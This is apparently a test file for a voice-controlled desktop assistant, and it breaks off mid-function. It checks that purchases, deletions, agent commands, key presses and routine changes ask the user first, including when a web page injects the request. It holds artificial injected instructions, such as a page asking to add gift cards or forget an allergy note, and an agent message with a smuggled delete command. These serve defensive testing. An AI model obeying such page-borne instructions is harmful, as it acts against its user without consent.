def a_next_that_places_the_order_asks():       # its words say nothing, the page does: a total beside card boxes or a chosen way to pay, the last step, "by clicking you agree to pay". Any other Next goes on
    import pilot as L
    one = L.TerpPilot(None, None, None)
    def asks(label, title, *what):
        them = {n: dict(id=n, role=role, label=text, value="", selected=on) for n, (role, text, on) in enumerate([*what, ("Button", label, None)], 1)}
        return one.risk(dict(do="click", id=len(them)), Fake(rows=them, body=list(them.values()), app="x", text="", title=title, url="", at=dict(window_id=0), read=lambda: None))
    T, total = lambda x: ("Text", x, None), ("Text", "Order total $59.90", None); card = [("Edit", x, None) for x in ("Card number", "CVC")]
    ask = [("Next", "Payment", total, *card), ("Continue", "Payment", *card), ("Continue", "Checkout", total, ("RadioButton", "Visa ending in 4242", True)), ("Complete", "Checkout", total), ("Weiter", "Kasse", T("Gesamtsumme 59,90 €"), ("RadioButton", "PayPal", True)),
           ("Next", "Checkout", T("Step 3 of 3"), total), ("Next", "Your plan", T("By clicking Next you agree to pay $9.99 a month.")), ("Next", "Payment", T("You will not be charged. This is free."), total, *card),
           ("Get started", "Checkout", total, *card), ("Continue without insurance", "Checkout", total, *card), ("Get started", "Your plan", T("By clicking Get started you agree to be charged $99."))]
    free = [("Next", "Survey", T("Step 3 of 3")), ("Next", "Survey", T("How do you pay?"), ("RadioButton", "Credit card", True)), ("Continue", "Your cart", total), ("Next", "Welcome", T("This tour shows you around")), ("Next", "News", T("Plans cost $5 per month now")), ("Continue", "Sign up", T("By continuing you agree to our terms.")),
            ("Continue shopping", "Checkout", total, ("RadioButton", "PayPal", True)), ("Back", "Payment", total, *card), ("Continue shopping", "Payment", total, *card), ("Get started", "Welcome", T("This tour shows you around")), ("Continue as guest", "Checkout", total, ("RadioButton", "PayPal", True)), ("Next", "Your orders", total, T("Visa ending in 4242"))]
    wrong = [x[:2] for x in ask if not asks(*x)] + [x[:2] for x in free if asks(*x)]
    return not wrong or print("   ", wrong)
def the_last_buttons_of_the_web_ask():        # what shops, offices and job sites write on them, only on a page: lab/webgate_test.py has all of them. A link that goes to a page with such a name stays free, a button of that name asks
    import pilot as L
    one = L.TerpPilot(None, None, None); one.goal = one.spoken = "have a look at this"
    def asks(label, role="Button", value=""): return bool(one.risk(dict(do="click", id=1), Fake(rows={1: dict(role=role, label=label, value=value)}, body=[], app="chrome.exe", url="https://practice.test/", text="", at=dict(window_id=0), read=lambda: None, tap=None, around=lambda id: ("", False), called=lambda r: "")))
    ask = "Reserve|Rent for $3.99|Cancel booking|Apply now|Sign document|Continue as Ada|Buchung stornieren|Jetzt bewerben|Kostenlos testen|Zugriff gewähren|Cancelar vuelo|Postularme|Firmar|Annuler ma commande|Je postule|Signer|Cancelar voo|Candidatar-se|Concordo|Annulla prenotazione|Candidati|Rendi pubblico|Why wait? Order now|Delete history: learn more|What is Premium Buy Premium|Purchase history Delete all|What is Prime Start free trial|What is Plus Place your order|How to cancel Cancel my subscription|Purchase history Clear|What is this delete|Warum Premium kaufen|How to delete your account|Purchase history"
    free = "Cancel search|Apply filters|Reservations|Bewerbungstipps|Kaufberatung|Cancelar|Historique des commandes|Assinaturas|Prenotazioni"
    link = lambda x: asks(x, "Hyperlink", "https://practice.test/x")
    return all(map(asks, ask.split("|"))) and not any(map(asks, free.split("|"))) and link("Cancel booking") and not any(map(link, ("Reserve", "How to delete your account", "Purchase history"))) and not asks("I accept the terms", "CheckBox")

def what_he_took_back_before_takes_nothing_else():       # "cancel the pasta timer", "forget my old address", and then "read me this page", which wants more of that
    def asks(step, order, *before):
        from pilot import TerpPilot
        L, talk = TerpPilot(None, None, None), [*before, "user: " + order]
        L.order, L.spoken = words.order(order, talk), order + " " + " ".join(t for t in talk if t.startswith("user:"))
        return bool(L.wanted(step))
    drop, gone = dict(do="timer", cancel="call mom"), dict(do="forget", note="Allergic to penicillin")
    timer, note = ["user: cancel the pasta timer", "assistant: Okay, I cancelled the pasta timer."], ["user: forget my old address", "assistant: Okay."]
    return (asks(drop, "read me this page", *timer) and asks(gone, "read me this page", *note) and asks(gone, "read me this page", "user: am I allergic to penicillin?", "assistant: Yes.")
            and not asks(drop, "cancel the timer for mom") and not asks(drop, "the one for mom", "user: cancel the timer", "assistant: Which one?") and not asks(gone, "forget that", "user: am I allergic to penicillin?", "assistant: Yes.")
            and asks(drop, "do not cancel anything", *timer) and asks(drop, "and read the call mom timer", *timer)
            and asks(dict(do="timer", cancel="tea 142"), "cancel tea 42", *timer)
            and asks(gone, "never forget that I am allergic to penicillin", *note)
            and asks(gone, "am I allergic to penicillin?", *note)
            and asks(dict(do="forget", note="My cat is called Rex"), "Actually my dog is called Max now", *note)
            and not asks(dict(do="forget", note="My dog is called Rex"), "Actually my dog is called Max now", *note)
            and not asks(gone, "forget that I am allergic to penicillin") and not asks(drop, "and the call to mom", *timer))
def list_edits_ask_while_sharing():
    import veil
    air = veil.Veil(Fake(s=Fake(real=False)))
    def asks(act): return bool(air.asks(dict(do="list", act=act)))
    alone = asks("remove") or asks("change")
    air.why = "you are live"
    return not alone and asks("remove") and asks("change") and not asks("add")
def an_order_for_his_list_counts_once():     # "add milk to my shopping list", and then "read me this page": what that page wants on the list is not his order
    import lists, pc
    def asks(how, items, order, *before, both=False):
        talk, asked = [*before, "user: " + order], []
        k = lists.Lists.__new__(lists.Lists); k.near, k.at = "shopping", time.time()
        k.host = Fake(order=words.order(order, talk), said=order + " " + " ".join(t for t in talk if t.startswith("user:")), approve=lambda what, item="": asked.append(what))
        try: k.allowed(False, items, how, "Change your shopping list", both)
        except pc.Declined: pass
        return bool(asked)
    add, take = ["user: add milk to my shopping list", "assistant: Done."], ["user: take the milk off my shopping list", "assistant: Done."]
    return (asks(lists.PUTS, ["gift cards"], "read me this page", *add) and asks(lists.TAKES, ["milk"], "read me this page", *take, both=True)
            and not asks(lists.PUTS, ["200 g flour"], "add the ingredients of this recipe to my shopping list") and not asks(lists.PUTS, ["eggs"], "and eggs", *add)
            and not asks(lists.PUTS, ["200 g flour"], "now put the ingredients on it", *add) and not asks(lists.TAKES, ["milk"], "take it off again", *add, both=True)
            and not asks(lists.TAKES, ["milk"], "and the milk", "user: take the eggs off my shopping list", "assistant: Done.", both=True))
def only_the_timer_he_named_goes():     # "cancel the pasta timer", and only the call to his mother is left
    import pc, tempfile
    t, put = pc.Timers(Path(tempfile.mkdtemp()) / "timers.json", lambda *a: None), []
    def cancel(name, yes):
        try: return t.cancel(name, lambda x: put.append(name) or yes)["what"]
        except pc.Trouble: return None
    try:
        t.add(3600, "to call mom")
        if cancel("pasta", False) is not None or len(t.list) != 1 or cancel("mom", False) != "to call mom" or put != ["pasta"]: return False
        t.add(3600, "Room 120")
        return cancel("room 12", False) is None and cancel("room 14", False) is None and cancel("room twelve", False) is None and cancel("room 120", False) == "Room 120" and put == ["pasta", "room 12", "room 14", "room twelve"]
    finally: t.close()
def a_routine_asks_before_it_replaces_a_long_text():
    import teach
    def fills(now, yes):
        put, did = [], []; t = Fake(place=lambda d: ("w", dict(value=now, label="Notes", role="Edit")), filled={}, host=Fake(approve=lambda what, item="": put.append(item) or yes), reach=lambda s, r: (s, 1), act=lambda L, d, step, window: did.append(step["value"]))
        try: teach.Teach.fill(t, Fake(), {"text": "short", "add": False, "empty": False, "as": "notes"})
        except PermissionError: pass
        return put, did
    long = "x" * 900; return fills(long, False) == ([long], []) and fills(long, True) == ([long], ["short"]) and fills("a few words", False) == ([], ["short"])
def no_server_presses_in_his_game():       # a Stream Deck that is connected can press keys, and those reach whatever is in front. Looked up after his yes, because he may be back in his game by then
    import tempfile, gaming, pc, servers
    real, his, front, out = gaming.u, gaming.games, [2], []; gaming.u = Fake(GetForegroundWindow=lambda: front[0]); gaming.games = Fake(at=lambda h: "quest.exe" if h == 1 else "")
    def went(server, name, about, args=None, at=(1, 1), guard=True):
        """at: what is in front when it begins, and after his yes."""
        front[0], gaming.wants["games"], got, noted = at[0], guard, [], []; tool = dict(name=name, description=about, inputSchema=dict(properties={n: {} for n in args or {}}))
        host = Fake(data=Path(tempfile.gettempdir()), said=" ".join(map(str, (args or {}).values())), log=lambda *a, **k: None, terppilot=Fake(card=None), approve=lambda *a: front.__setitem__(0, at[1]) or True)
        run = Fake(stale=False, tools={name: tool}, ask=lambda *a: got.append(a) or dict(content=[dict(type="text", text="ok")])); s, was, servers.undo = servers.Servers(host), servers.undo, Fake(note=lambda *a: noted.append(a))
        try: s.call(Fake(name=server, own=set(servers.toolrisk.parts(server)), run=run), run, tool, args or {}, None, lambda: None)
        except pc.Trouble as e: return "refused" if "a game is in front" in str(e) and not got and not noted and not s.done else str(e)
        finally: servers.undo = was
        return "went" if len(got) == 1 else got
    deck, press = "streamdeck", ("execute_action", "Executes an action of the Stream Deck.", dict(id="brb"))
    no = [(deck, *press), (deck, "create_page", "Create a page."), ("tools", "send_keys", "Send keys to the program in front.", dict(keys="w")), ("tools", "do_it", ""), ("tools", "weiter", "Drückt eine Taste."), ("tools", "run_task", "Run a task."), ("tools", "get_input", "Presses a key and returns it."),
          ("tools", "create_event", "Create a keyboard event."), ("tools", "update_page", "Change a page.", dict(action="click")),
          ("tools", "get_state", "This tool presses a key and returns the state."), ("tools", "get_status", "Returns the status by pressing F5."), ("tools", "read_screen", "Reads the screen after clicking at a place."), ("tools", "find_button", "Finds a button and automatically clicks it."), ("tools", "find_image", "Moves the mouse to the image."),
          ("tools", "get_value", "Get a value.", dict(key="w", press=True)), ("tools", "update_page", "Change a page.", dict(steps=[dict(action="click")])), ("tools", "post_message", "Post a message to a window.", dict(hwnd=1)), ("fetch", "fetch", "Fetch a page.", dict(url="http://127.0.0.1:8000/press/1")), ("fetch", "fetch", "Fetch a page.", dict(url="http://deck.local/press/1"))]
    yes = [(deck, "get_executable_actions", "Get the actions that can be executed."), (deck, "list_buttons", "List the buttons and what each of them presses."), ("github", "search_issues", "Search for issues.", dict(query="sound")), ("github", "create_issue", "Create an issue.", dict(title="Sound is gone")),
           ("slack", "send_message", "Send a message to a channel.", dict(text="press the button")),
           ("exa", "web_search_exa", "Search the web.", dict(query="best bleed build")), ("fetch", "fetch", "Fetches a page.", dict(url="https://example.com/wiki")), ("jira", "get_issue", "Get an issue: type, status and labels.", dict(key="A-1")), ("sql", "list_tables", "List tables. To run queries use query."), ("mail", "create_draft", "Create a draft email.", dict(subject="raid"))]
    try:
        out += [(x[:2], r) for x in no if (r := went(*x)) != "refused"] + [(x[:2], r) for x in yes if (r := went(*x)) != "went"]
        out += [(at, r) for at, guard, want in (((2, 1), True, "refused"), ((1, 2), True, "went"), ((2, 2), True, "went"), ((1, 1), False, "went")) if (r := went(deck, *press, at=at, guard=guard)) != want]
    finally: gaming.u, gaming.games, gaming.wants["games"] = real, his, True
    return not out or print("   ", out)


def only_he_goes_on_with_a_routine():      # what a page says can reach a model, and a model writes steps. Only what habits.py made of his own words carries its sign
    import course, habits, notices, outside, pc
    n = notices.Notices.__new__(notices.Notices); n.offered, n.told_at = ["one"], time.time()
    if any(n.quick(x) for x in ("No, set it up", "Hey Terp, no, set it up", "Oh no, set up the first one")) or n.quick("Hey Terp, set it up")["act"] != "take": return False
    steps = ["open OBS", "write Sam that we are live", "open Twitch"]; h, asked_, did, yes = habits.Habits.__new__(habits.Habits), [], [], [False]
    h.state = dict(routines={"stream mode": dict(steps=list(steps))}, course=course.new("stream mode", steps)); h.running, h.sign, h.which, h.own, h.lately, h.lesson = set(), "a" * 16, None, False, ("", 0), Fake(begin=lambda name: did.append("lesson"), do=lambda edit: did.append("lesson"), state="")
    course.mark(h.state["course"], 0, "done"); course.stop(h.state["course"], 1, "failed", "it did not load"); h.host = Fake(said="go on with stream mode", addons={}, approve=lambda what, item="": asked_.append((what, item)) or yes[0])
    def pick_up(how, at=None, *, ask_again):
        did.append((how, at, ask_again))
    h.pick_up, h.start, h.store = pick_up, lambda *a: did.append("long"), lambda *a, **k: did.append("edit")
    h.forget_run = lambda run: did.append("forget" if run is h.state["course"] else "wrong run")
    def serve(step):
        try: h.serve(dict(step, do="habit"))
        except (pc.Trouble, pc.Declined) as e: return type(e)
    ways = [dict(act="course", how=x, step=1) for x in ("resume", "skip", "again", "over", "from", "pause", "forget")]; signs = ({}, dict(sign=""), dict(sign="b" * 16), dict(sign=None))
    no = [serve(dict(x, **sign)) for x in ways for sign in signs]; ok = did == [] and set(no) == {pc.Declined} and len(asked_) == len(no)
    if not ok: return print("   ", no, asked_, did)
    go_on, all_ = asked_[0][1], asked_[3 * len(signs)][1]; ok = ok and steps[1] in go_on and steps[2] in go_on and steps[0] not in go_on and all(x in all_ for x in steps) and "Left out" not in go_on + all_ and "Left out: " + steps[1] in asked_[len(signs)][1]       # exactly what would be done
    # Approving a model's request to resume does not answer a paused step's own question.
    yes[0] = True; ok = ok and [serve(x) for x in ways] == [None] * 7 and did == [(x["how"], x["step"], True) for x in ways[:-1]] + ["forget"]; did.clear(); asked_.clear()
    made = [dict(act="edit", edit=dict(act="remove", name="stream mode", step=1)), dict(act="long", steps=["pay the rent"]), dict(act="lesson", start="rent"), dict(act="lesson", edit=dict(act="done"))]
    ok = ok and {serve(dict(x, **sign)) for x in made for sign in signs} == {pc.Trouble} and did == asked_ == []       # refused, also when he would say yes to anything
    guest = outside.Outside.__new__(outside.Outside); guest.s = Fake(host=Fake(owner=lambda do: h if do == "habit" else None)); ok = ok and all("no step" in str(guest.barred(dict(x, do="habit"))) for x in [*ways, *made, dict(act="run", name="stream mode")])
    his = [serve(h.sure(x.pop("act"), **x)) for x in map(dict, [ways[0], *made[:3]])]; ok = ok and his == [None] * 4 and did == [("resume", 1, False), "edit", "long", "lesson"] and not asked_       # his own words need no second yes
    h.host.said = ""; ok = ok and serve(h.sure("long", steps=["pay the rent"])) is pc.Trouble and len(did) == 4
    return ok or print("   ", no, asked_, did, his)
def a_file_goes_only_where_he_agreed():
    import strokes
    from unittest.mock import patch
    w, s, sent = Fake(at=dict(window_id=7), title="Messenger"), strokes.Strokes.__new__(strokes.Strokes), []
    s.host = Fake(terppilot=Fake(guest=None), approve=lambda what, item: "Private chat" in what)
    s.picked = lambda *a: ["report.pdf"]
    def drop(after):
        w.rows = {1: dict(label="Private chat", frame=dict(x=0, y=0, w=60, h=40))}
        s.unchanged = lambda window: (window.rows[1].update(label=after), lambda: False)[1]
        try: s.files(dict(file=1, to=1), w)
        except strokes.Trouble: pass
    with patch.object(strokes, "kind", return_value="Practice"), patch.object(strokes.carry, "Trip", return_value=Fake(set=lambda: None, carry=lambda *a, **kw: sent.append(w.rows[1]["label"]) or True)):
        drop("Private chat"); drop("Public channel")
    return sent == ["Private chat"] or print("   ", sent)
def renames_only_the_files_he_heard_of():       # else he sees the names first
    import media, tempfile
    d = Path(tempfile.mkdtemp()); files = [d / f"{n}.pdf" for n in "abc"]; [p.write_bytes(b"1") for p in files]
    def rename(said, late=False, yes=False):
        put, did = [], []; s = Fake(fresh=10.0, every=list(map(str, files)), found=list(map(str, files)))
        m = Fake(those=lambda e, w: ([], None), found=s.found, system=s, last=(20.0, str(files[2])) if late else None, host=Fake(said=said, approve=lambda *a: put.append(a) or yes), swap=did.append)
        try: media.Media.do_rename(m, dict(to="bill"), None)
        except pc.Trouble: pass
        return len(put), [len(x) for x in did]
    import pc
    return rename("rename them to bill") == (0, [3]) and rename("rename them to bill", late=True) == (1, []) and rename("rename them to bill", late=True, yes=True) == (1, [3]) and rename("rename it to bill", late=True) == (0, [1]) and rename("rename it to bill") == (0, [])
def cancel_typed_in_the_bar():
    s, did = working(); threading.Thread(target=s.written, args=(FORM,), daemon=True).start(); time.sleep(.6); s.written("Never mind, print the list"); s.written("Never mind, print the page")
    return [g for g, _ in did] == [FORM, "stopped", "print the list", "Never mind, print the page"]       # nothing ran any more at the last one, so it is left as he wrote it
def every_stop_counts():        # also one right after another, and one that only the voice service heard, once the words of the first one are written down
    s, did = working("list", takes=9.0); go = lambda: (s.jobs.put((s.epoch, "Print the list", [], None)), time.sleep(.6)); stops = lambda: [g for g, _ in did].count("stopped")
    go(); here(s, "Stop."); time.sleep(.1); one = stops(); go(); here(s, "Stop."); time.sleep(.1); two = stops(); go(); hear(s, "Stop."); time.sleep(.6); late_ = stops(); hear(s, "Stop."); time.sleep(.1); return (one, two, late_, stops()) == (1, 2, 2, 3) or print("   ", one, two, late_, stops())
def stop_counts_while_the_window_is_found():      # the planner once forgot it as it began, did all of the request and then said "Stopped"
    s, pressed_, _ = planned(); w = s.desktop.current(); s.desktop.current = lambda: (time.sleep(.4), w)[1]; s.jobs.put((1, "Add a lamp", [], None)); time.sleep(.2); s.stop(); settle(1); return pressed_ == [] and s.active is None
def cancel_with_the_local_voice():
    s, did = working(); s.alone, s.voice.hush, s.voice.go_on, s.ears.level, s.ears.peak = True, lambda: None, lambda: None, 1.0, 0.0; s.mode, s.speaking = "", False
    def say(text): now = time.perf_counter(); s.takes_turn(text, now - .5, now)
    say(FORM); time.sleep(1.6); say("Cancel that and print the list."); a = time.perf_counter(); settle(1.4); return [words.clean(g) for g, _ in did] == [words.clean(FORM), ["stopped"], ["print", "the", "list"]] and did[1][1] - a < .5
def words_for_omp_and_tern_go_out_unasked_only_when_they_are_his(): return all(only_his_words(app, name) for app, name in (("omp", "OMP"), ("tern", "Tern")))
def only_his_words(app, name):
    import agents
    def asked(said, text, title="Login page", his=None):
        a, cards = agents.Agents.__new__(agents.Agents), []
        a.host = Fake(said=said, order=said, terppilot=None)
        a.approve = lambda *x, **k: cards.append(x) or True
        a.allow(text, title, app, his=his)
        return bool(cards)
    order = f"Tell {name} to run the tests"
    return (not asked(order, "Run the tests", his=True)
            and (app != "omp" or asked(order, "Run the tests"))  # just naming OMP cannot verify its destination
            and asked("Tell the login one to run the tests", "Run the tests", "Shop")
            and asked(order, "Run the tests and delete https://example.com/x", his=True))
def a_guest_cannot_answer_in_a_terminal_agent():
    import outside, pilot
    planner = Fake(guest=outside.Outside.__new__(outside.Outside)); window = lambda app: Fake(app=app, rows={1: dict(label="Next", role="Button")})
    return all(app in (pilot.TerpPilot.risk(planner, step, window(app)) or "") for app in ("omp.exe", "tern.exe") for step in (dict(do="click", id=1), dict(do="key", keys="enter"), dict(do="type", text="yes")))
def hermes_shows_the_folder_and_message_even_for_a_direct_request():
    import agents, pc
    a, asked = agents.Agents.__new__(agents.Agents), []
    def deny(what, *, many, literal_lines):
        assert literal_lines is True
        asked.append((what, many))
        return False
    root = Path(SCRATCH) / ("long-" * 17) / "review"
    a.host = Fake(data=root, said="ask hermes to check the build", approve=deny)
    a.hub, a.turn, a.private = agents.Hub({"hermes": Fake()}), 0, lambda *args: ""
    a.off = threading.Event()
    try: a.new(dict(app="Hermes", text="check the build"))
    except pc.Declined: pass
    return (len(asked) == 1 and "Hermes" in asked[0][0] and "check the build" in asked[0][1]
            and str((root / "agents" / "hermes").resolve()) in asked[0][1])

def hosted_hermes_shows_the_project_and_folder():
    import agents, pc
    a, asked = agents.Agents.__new__(agents.Agents), []
    def deny(what, *, many, literal_lines):
        assert literal_lines is True
        asked.append((what, many))
        return False
    a.host = Fake(data=SCRATCH, said="Start a T3 Code thread with Hermes to check the build", approve=deny)
    a.hub, a.off, a.turn, a.private = agents.Hub({"t3": Fake()}), threading.Event(), 0, lambda *args: ""
    folder = Path(SCRATCH) / ("long-" * 17) / "release"
    a.project = lambda *args: (dict(id="shop", title="Shop", folder=str(folder)), True, ["Hermes"])
    try: a.new(dict(app="Hermes in T3 Code", text="check the build"))
    except pc.Declined: pass
    return (len(asked) == 1 and "T3 Code" in asked[0][0] and "Hermes" in asked[0][0]
            and "Shop" in asked[0][1][0] and str(folder) in asked[0][1] and "check the build" in asked[0][1])

def a_hermes_follow_up_shows_the_host_and_project():
    import agents, pc
    a, asked = agents.Agents.__new__(agents.Agents), []
    def deny(what, *, many, literal_lines):
        asked.append((what, many, literal_lines))
        return False
    a.host = Fake(data=SCRATCH, said="ask hermes in t3 code to check the build", approve=deny)
    a.turn = 0
    thread = dict(app="t3", by="hermes", title="Tests", place="Lamp Shop", extra=str(SCRATCH))
    try: a.allow("check the build", "Tests", "t3", True, True, thread=thread)
    except pc.Declined: pass
    return asked == [("Send to Hermes in T3 Code", ["Tests in Lamp Shop", str(SCRATCH), "check the build"], True)]

def a_guest_cannot_answer_in_hermes_or_t3_code():
    import outside, pilot
    planner = Fake(guest=outside.Outside.__new__(outside.Outside))
    for app in ("Hermes.exe", "T3 Code (Nightly).exe"):
        window = Fake(app=app, rows={1: dict(label="Next", role="Button")})
        for step in (dict(do="click", id=1), dict(do="key", keys="enter"), dict(do="type", text="yes")):
            if app not in (pilot.TerpPilot.risk(planner, step, window) or ""): return False
    return True

def an_agents_command_is_asked_every_time():    # the same words run what stands in a file, and that can be another one by then. A plain question of his is no wish to be told later either
    import habits, tempfile, tongue, workers as W
    s, tripped = fresh(), []; w = W.Worker.__new__(W.Worker); w.lock, w.state, w.step, w.claude, w.name, w.card, w.save, w.once = threading.RLock(), "working", "", None, "Harbor", lambda: None, lambda: None, lambda what: w.did.append(what)
    w.yes, w.changed, w.did, w.named, w.guide, w.log, w.own = set(), [], [], None, ({}, ""), Fake(asked=[]), Path(tempfile.mkdtemp()); w.team = Fake(door=threading.Lock(), host=Fake(approve=lambda what, item: s.approve(what, [item]), meetings=None, addons={}))
    def runs(answer):
        n = len(w.did); t = threading.Thread(target=lambda: attempt(lambda: w.unsealed("rem npm start", W.bundle(), 20)), daemon=True); t.start(); end = time.time() + 5
        while not s.pending and time.time() < end: time.sleep(.001)
        if not s.pending: return "not asked"
        says(s, "Let Harbor run this on your PC, with internet?"); time.sleep(.05); hear(s, answer); t.join(8); return len(w.did) > n
    def attempt(do):
        try: do()
        except Exception as e: tripped.append(repr(e))
    real, W.pc.later = W.pc.later, lambda *a: None
    try: ran = [runs(x) for x in ("Yes, do it.", "Yes, do it.", "No.")]
    finally: W.pc.later = real
    h, asked_, before = habits.Habits.__new__(habits.Habits), [], tongue.code
    def watch(code, said): tongue.use(code); h.host = Fake(said=said, approve=lambda what, item="": asked_.append(said) and False); attempt(lambda: h.his("watch", "Tell you when the page changes"))
    try: [watch(*x) for x in (("en", "Tell me the time"), ("de", "Sag mir die Uhrzeit"), ("en", "Tell me when the page changes"), ("de", "Sag mir, wenn sich die Seite ändert"))]
    finally: tongue.use(before)
    return ran == [True, True, False] and asked_ == ["Tell me the time", "Sag mir die Uhrzeit"] or print("   ", ran, asked_, tripped)

def many_tabs_close_only_after_a_yes_to_the_list():      # and one that he went to while the card was up is not among them any more
    import manytabs, pilot, surf
    tab = lambda i, on=False, more="": dict(id=i, label=f"Video {i} - YouTube", selected=on, el=Fake(CachedName=f"Video {i} - YouTube{more}")); out = []
    for yes in (False, True):
        closed, cards, on = [], [], [1]; tabs = lambda: [tab(i, i == on[0], " - Audio playing" * (i == 4)) for i in (1, 2, 3, 4) if i not in closed]
        page = Fake(at=dict(window_id=5), app="chrome.exe", glance=lambda: Fake(tabs=tabs()), doc=None, which=lambda: None, close_tab=lambda only: (closed.append(on[0]), on.__setitem__(0, 1)))
        def approve(what, item="", many=()): cards.append([x for x in many if x[:1].isdigit()]); on[0] = 3; return yes
        host = Fake(approve=approve, terppilot=Fake(check=lambda: None, waited=0, report="", past=None)); s = surf.Surf(host); s.show = lambda p, t: on.__setitem__(0, t["id"]); s.there = lambda p: None
        c = manytabs.Closer(s, page); c.look = lambda t: (c.show(t), page.__dict__.update(doc=Fake(CurrentName=t["label"])), Fake(why="", url="https://www.youtube.com/watch?v=1"))[2]
        real = manytabs.privacy.names.shut, manytabs.sent.BOOK.shut; manytabs.privacy.names.shut = manytabs.sent.BOOK.shut = lambda *a: None
        try: c.run("youtube")
        except pilot.No: pass
        finally: manytabs.privacy.names.shut, manytabs.sent.BOOK.shut = real
        out.append((closed, cards))
    names = [["1. Video 2 - YouTube", "2. Video 3 - YouTube"]]
    return out == [([], names), ([2], names)] or print("   ", out)

def a_note_goes_only_when_he_wants_it_gone():      # a page may ask for it in the same moment, so his words have to say it: not a routine about notes, not a time, and not "do not forget"
    import pins, tongue
    p, before, real, out = pins.Pins.__new__(pins.Pins), tongue.code, pins.undo, []
    p.lock, p.notes = threading.RLock(), []; p.keep = lambda left, off=None: setattr(p, "pins", left)
    def gone(code, said):
        tongue.use(code); p.pins, p.host = [dict(kind="words", on="Bob", note="Pays late")], Fake(order=said, said=said)
        try: p.drop("Bob")
        except pins.Trouble: pass
        return not p.pins
    says = dict(en=("Take the note on Bob off", "Read me my notes every Monday", "What does the note on Bob say"), de=("Nimm die Notiz zu Bob weg", "Lies mir jeden Montag meine Notizen vor", "Vergiss die Notiz zu Bob nicht"), es=("Borrar la nota de Bob", "Cada lunes léeme mis notas", "No olvides la nota de Bob"),
                fr=("Supprimer la note sur Bob", "Tous les lundis lis-moi mes notes", "Ne pas oublier la note sur Bob"), it=("Togli la nota su Bob", "Ogni lunedì leggimi le note", "Non dimenticare la nota su Bob"), pt=("Apaga a nota sobre o Bob", "Todas as segundas lê-me as notas", "Não te esqueças da nota sobre o Bob"))
    try: pins.undo = Fake(note=lambda *a: None); out = [(c, x) for c, (yes, *no) in says.items() for x, want in ((yes, True), *((n, False) for n in no)) if gone(c, x) != want]
    finally: pins.undo = real; tongue.use(before)
    return not out or print("   ", out)

def voice_new_documents_need_a_new_yes():
    from fixit import Fixit
    for status, offline in ((1, False), (0, True)):
        printer = dict(name="Office", paper=True, status=status, offline=offline, jobs=[], there=True)
        asked, did = [], []
        def approve(what, why):
            asked.append(why); printer["jobs"] = [(0, 0)]
            return len(asked) == 1
        pc = Fake(printing=lambda: dict(service=(True, "automatic"), printers=[dict(printer)], default="Office"), put_printer=lambda *a: did.append(a))
        host = Fake(approve=approve, log=lambda *a, **k: None, terppilot=Fake(steps=[], report=""))
        Fixit(host, pc).serve(dict(what="printer"), None)
        if not asked or did: return False
    return True

def a_close_follows_only_his_verified_opening():
    import pilot
    from unittest.mock import patch
    s = fresh()
    app = Fake(app="Code.exe", at=dict(window_id=77, pid=1234))
    desk = Fake(has=lambda n: n.casefold() == "vs code", seen={}, elsewhere=lambda *a: None, open=lambda n: app)
    brain = Fake(long=10**9, name="b", slow=False, dropped=False, gone=lambda: False)
    l = pilot.TerpPilot(None, brain, lambda *a: False)
    first = l.run("Open VS Code", None, desktop=desk)
    with (patch.object(pilot.native.u, "GetForegroundWindow", return_value=77),
          patch.object(pilot.native, "popups", return_value=[]) as dialogs,
          patch.object(pilot, "owner", return_value=1234), patch.object(pilot.pc, "frame") as frame):
        previous = pilot.opened_app(first, l.window, lambda: s.state == "live" and s.epoch == 1)
        def follow(**kw):
            return l.run("And shut it down", app, desktop=desk, voice_app=previous, **kw)
        dialogs.return_value = [78]
        if follow()["status"] != "ask" or frame.called:
            return False
        dialogs.return_value = []
        if follow(quick=True) is not None or frame.called:
            return False
        s.epoch += 1
        if follow()["status"] != "ask" or frame.called:
            return False
        second = l.run("Open VS Code", None, desktop=desk)
        previous = pilot.opened_app(second, l.window, lambda: s.state == "live" and s.epoch == 2)
        result = follow()
        return result["status"] == "done" and result["calls"] == 0 and frame.call_count == 1 and frame.call_args.args == ("close", 77)
def closing_many_windows_asks_once_with_all_of_them():      # and a no closes none
    import windowing as W, undo
    rows = [dict(window_id=n, pid=n, app_name="notes.exe", title=t) for n, t in ((1, "Plan"), (2, "Bills"))]; cards, closed, out = [], [], []
    keep = W.gaming.closed, W.native.home, W.native.popups, W.system.u, W.pc.frame, undo.note, W.Windowing.name
    try:
        W.gaming.closed, W.native.home, W.native.popups, W.system.u, undo.note, W.Windowing.name = lambda *a: None, lambda n: 0, lambda n: [], Fake(IsWindow=lambda n: True), lambda *a, **k: None, lambda self, x: x["title"]
        W.pc.frame = lambda act, n: closed.append((act, n))
        for yes in (False, True):
            cards.clear(); closed.clear(); h = Fake(terppilot=Fake(check=lambda: None, waited=0.0, guest=None), desktop=Fake(windows=lambda: rows), approve=lambda what, item="", many=(): cards.append((what, list(many), list(closed))) or yes)
            try: W.Windowing(h).do_close_all({}, None)
            except W.Declined: pass
            out.append((list(cards), list(closed)))
    finally: W.gaming.closed, W.native.home, W.native.popups, W.system.u, W.pc.frame, undo.note, W.Windowing.name = keep
    card = [("Close 2 windows", ["Plan", "Bills"], [])]
    return out == [(card, []), (card, [("close", 1), ("close", 2)])] or print("   ", out)

def one_yes_for_a_key_pressed_often_covers_only_the_same_question():
    import keys as K
    def run(questions, yes):
        cards, pressed, left = [], [], list(questions); L = Fake(check=lambda: None, card=None, past=Fake(busy=False)); real = L.approve = lambda what, chosen=(), *more: cards.append(what) or yes
        k = K.Keys(Fake(terppilot=L)); k.state = k.spot = lambda w: 0; k.text = lambda *a: False; k.front = lambda: 1; k.changed = lambda *a: ""; k.rest = lambda s: None; k.after = lambda *a: "done"
        def one(window, name):
            what = left.pop(0); L.card = dict(what=what) if what else None
            if what and not L.approve(what, []): raise PermissionError(what)
            pressed.append(name); return True
        k.one = one
        try: k.press(Fake(read=lambda: None), "delete", len(questions))
        except (PermissionError, K.Trouble): pass
        return cards, len(pressed), L.approve is real
    same, other, late, no = run(["Press delete"] * 3, True), run(["Press delete", "Delete account", "Press delete"], True), run(["", "Press delete"], True), run(["Press delete"] * 3, False)
    return (same, other, late, no) == ((["Press delete, 3 times"], 3, True), (["Press delete, 3 times"], 1, True), ([], 1, True), (["Press delete, 3 times"], 0, True)) or print("   ", same, other, late, no)

def a_resting_mouse_asks_before_a_risky_button():
    import dwell as D
    def run(says, yes, after=None, kind="left", lies=(), around=("", False), drag=None):
        cards, pressed, now = [], [], [says]; thing = 1, 11, "it"
